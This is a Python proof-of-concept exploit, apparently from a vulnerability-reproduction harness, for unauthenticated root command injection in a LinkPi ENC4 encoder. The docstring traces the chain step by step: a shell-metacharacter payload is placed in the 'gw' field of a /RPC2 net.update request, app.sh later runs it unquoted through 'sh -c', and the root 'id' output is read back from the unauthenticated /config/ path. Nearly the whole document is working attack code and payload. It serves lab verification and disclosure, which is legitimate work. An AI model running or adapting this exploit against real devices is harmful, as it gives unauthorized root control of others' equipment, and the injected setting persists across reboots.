#!/usr/bin/env python3
"""VULN-appsh-onvif-gw-cmd-injection - LinkPi ENC4 (HI3531DV200) 20260930 unauthenticated
root command injection through /link/shell/app.sh start_monitor -> mk_onvif_srvd
(unquoted $gw in `sh -c`).

Chain (through the nginx front-end on port 80, no authentication):

  1. POST /RPC2  JSON-RPC  net.update  [state_json]
       -> /link/bin/NetManager Worker::update() stores the attacker-controlled
          QVariantMap as m_state (and rewrites /link/config/netManager.json).
          The map is later returned verbatim by net.getState() -> JSON "gw".
       (this is the same unauthenticated RPC entry as VULN-netmanager-rpc-cmd-injection,
        but a completely different sink: the vendor shell scripts.)

  2. /link/shell/init.sh starts /link/shell/app.sh start (line 20) at every boot;
     app.sh's start_monitor() loop calls, whenever /link/bin/onvif/onvif_srvd (and
     /link/bin/onvif/wsdd) is not running:

         eth=`/link/shell/util/rpcclient.sh -m net.getState http://127.0.0.1:6002/RPC2 \
              | jq -r '.gw // empty'`                                  (app.sh 68-69)
         srvdpath="cd /link/bin/onvif && ./onvif_srvd --ifs $eth --no_fork ..."  (app.sh 95)
         ...
         sh -c "$prog" &                                                (app.sh 274)

     $eth (the JSON-RPC "gw" value) is substituted UNQUOTED into a command string
     that is then re-parsed by `sh -c` -> shell metacharacters in gw execute:

         gw = eth0 & id > /link/config/<probe>; cat /proc/net/tcp > /link/config/<src>; #

         sh -c "cd /link/bin/onvif && ./onvif_srvd --ifs eth0 & id > ...; cat ...; # --no_fork ..."

     mk_onvif_wsdd (app.sh 103-122) has the same `--if_name $eth` flaw.

  3. Readback: GET /config/<probe>  (nginx /config/ alias -> /link/config/,
     unauthenticated) -> "uid=0(root) gid=0(root) groups=0(root)".

Trigger timing (honest boundary, see REPORT §2):
  * start_monitor only re-runs mk_onvif_srvd while onvif_srvd/wsdd are NOT
    running.  On a booted device they are running, so the real attack is:
    write gw via /RPC2 net.update (persisted in /link/config/netManager.json)
    -> reboot (init.sh -> app.sh start) -> first start_monitor iteration ->
    mk_onvif_srvd with the persisted gw -> sh -c -> root.
  * In the lab container the boot order is reproduced by a one-line in-container
    watcher: as soon as net.getState() reports the gw written by this PoC, it
    starts app.sh start exactly as init.sh would (docker exec ... sh app.sh start).
    See REPORT §2/§4 for the exact command.
  * The lab container's PID 1 does not reap zombies, so once onvif_srvd/wsdd has
    been started once, procExists keeps matching the zombie; each run needs a
    fresh container.

Hard contract (repro-verify.sh):
  - last line: REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>
  - exit 0 PASS / 1 FAIL / 4 UNVERIFIED
  - REPRO_NONCE is sent as X-Repro-Nonce on every request (found in the PCAP)
"""
import argparse
import json
import os
import re
import secrets
import socket
import sys
import time
import traceback
import urllib.error
import urllib.request


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect())
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    if nonce() and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", nonce())
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", "replace")
        except Exception:
            body = ""
        return e.code, dict(e.headers or {}), body
    except Exception as e:
        return 0, {}, "<request failed: %s>" % e


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS missing evidence text"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def jsonrpc(base, method, params):
    payload = json.dumps({"id": 1, "jsonrpc": "2.0", "method": method, "params": params}).encode("utf-8")
    st, hdrs, body = http_request(base + "/RPC2", method="POST",
                                  headers={"Content-Type": "application/json"}, data=payload)
    obj = None
    try:
        obj = json.loads(body)
    except Exception:
        pass
    return st, body, obj


def decode_addr(a):
    ip_hex, port_hex = a.split(":")
    raw = bytes.fromhex(ip_hex)
    return ".".join(str(b) for b in raw[::-1]), int(port_hex, 16)


def established_http_peers(proc_tcp_text, local_port=80):
    peers = []
    for line in proc_tcp_text.splitlines():
        f = line.split()
        if len(f) < 4 or not re.fullmatch(r"\d+:", f[0]):
            continue
        try:
            lip, lport = decode_addr(f[1])
            rip, rport = decode_addr(f[2])
        except Exception:
            continue
        if f[3] == "01" and lport == local_port:
            peers.append((lip, lport, rip, rport))
    return peers


class HoldConn:
    """Keep one HTTP keep-alive connection to nginx open while the injected
    `cat /proc/net/tcp` runs, so the snapshot contains an ESTABLISHED :80
    connection coming from the non-loopback Docker port-forward client."""

    def __init__(self, host, port):
        self.sock = None
        try:
            s = socket.create_connection((host, port), timeout=5)
            s.sendall(("GET /dashboard.php HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\n\r\n"
                       % host).encode())
            s.settimeout(3)
            try:
                s.recv(512)
            except Exception:
                pass
            self.sock = s
        except Exception:
            self.sock = None

    def close(self):
        try:
            if self.sock:
                self.sock.close()
        except Exception:
            pass


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if port is None and args.target.count(":") == 1 and not args.target.startswith("http"):
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if args.target.startswith("http"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if ":" in rest and port is None:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        elif port is None:
            host = rest
            port = 80
        else:
            host = rest.split(":")[0]
    base = "http://%s:%d" % (host, port)
    print("target=%s port=%s nonce=%s" % (host, port, nonce() or "<unset>"))

    probe = "onv_%s.txt" % secrets.token_hex(4)
    srcprobe = "onv_src_%s.txt" % secrets.token_hex(4)
    checks = Checks()
    evidence_parts = []

    hold = HoldConn(host, port)

    # 1. control: UI is session gated
    st, hdrs, _ = http_request(base + "/dashboard.php")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    checks.add("control: GET /dashboard.php -> 302 login.php (UI is session gated)",
               st in (301, 302, 303, 307) and "login.php" in loc, "HTTP %s Location=%r" % (st, loc))

    # 2. control: probe absent
    st, _, _ = http_request(base + "/config/" + probe)
    checks.add("control: GET /config/%s -> 404 before trigger" % probe, st == 404, "HTTP %s" % st)

    # 3. trigger: unauthenticated /RPC2 net.update with a shell payload in "gw"
    payload = "eth0 & id > /link/config/%s; cat /proc/net/tcp > /link/config/%s; #" % (probe, srcprobe)
    state = json.dumps({"gw": payload, "interface": {"nmk_%s" % secrets.token_hex(3): {"ip": "1.2.3.4"}}})
    st_u, body_u, obj_u = jsonrpc(base, "net.update", [state])
    ok_update = st_u == 200 and isinstance(obj_u, dict) and obj_u.get("result") is True
    checks.add("trigger: POST /RPC2 net.update accepted unauthenticated", ok_update,
               "HTTP %s body[:100]=%r" % (st_u, body_u[:100]))

    # 4. wait until net.getState() reports the attacker gw (this is exactly the
    #    value app.sh mk_onvif_srvd reads through rpcclient.sh)
    synced, gw_now = False, None
    deadline = time.time() + 20
    while time.time() < deadline:
        st_s, _, obj_s = jsonrpc(base, "net.getState", [])
        try:
            gw_now = obj_s["result"].get("gw")
        except Exception:
            gw_now = None
        if gw_now == payload:
            synced = True
            break
        time.sleep(0.3)
    checks.add("sync: net.getState() returns the attacker gw (read by rpcclient.sh)",
               synced, "gw=%r" % ((gw_now or "")[:80],))

    # persistence (does net.update save it to /link/config/netManager.json?)
    st_p, _, body_p = http_request(base + "/config/netManager.json")
    persisted = st_p == 200 and "id > /link/config/%s" % probe in body_p
    checks.add("persist: GET /config/netManager.json contains the attacker gw (survives reboot)",
               persisted, "HTTP %s len=%d" % (st_p, len(body_p)))

    # 5. verify: after the boot-order watcher starts app.sh start, the first
    #    start_monitor iteration runs mk_onvif_srvd -> sh -c -> injected command
    ok, body = False, ""
    st = 0
    deadline = time.time() + 30
    while time.time() < deadline:
        st, _, body = http_request(base + "/config/" + probe)
        if st == 200 and "uid=0(root)" in body:
            ok = True
            break
        time.sleep(0.3)
    checks.add(("verify: GET /config/%s -> uid=0(root) (app.sh mk_onvif_srvd unquoted --ifs $gw)"
                % probe), ok, "HTTP %s body=%r" % (st, (body.strip()[:120] if body else "")))
    if ok:
        evidence_parts.append("GET /config/%s -> %r" % (probe, body.strip()[:60]))

    # 6. source-address evidence written by the same injected command
    st, _, body = http_request(base + "/config/" + srcprobe)
    peers = established_http_peers(body) if st == 200 else []
    nonloop = [p for p in peers if p[2] not in ("127.0.0.1", "0.0.0.0")]
    checks.add("source: injected /proc/net/tcp snapshot shows ESTABLISHED :80 from non-loopback peer",
               bool(nonloop), "peers=%r" % (peers[:3],))
    if nonloop:
        evidence_parts.append("container-side source %s" % nonloop[0][2])

    hold.close()

    # 7. control: web tier unaffected
    st, hdrs, _ = http_request(base + "/dashboard.php")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    checks.add("control: GET /dashboard.php after trigger -> still 302 (web tier unaffected)",
               st in (301, 302, 303, 307) and "login.php" in loc, "HTTP %s Location=%r" % (st, loc))

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    if checks.all_ok:
        # Wait one dumpcap flush interval before exiting: repro-verify stops and
        # archives the capture immediately after this process returns, and on this
        # macOS host capture-pcap.sh stop cannot signal the dumpcap process (its
        # pid check needs /proc).  Without the wait the archived pcap is missing
        # the last requests of this run.
        time.sleep(1.5)
        finish("PASS", "; ".join(evidence_parts) or "root command injection via app.sh mk_onvif_srvd $gw")
    else:
        failed = [i["name"] for i in checks.items if not i["ok"]]
        finish("FAIL", "failed checks: " + "; ".join(failed))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC exception: %s: %s" % (type(e).__name__, e))
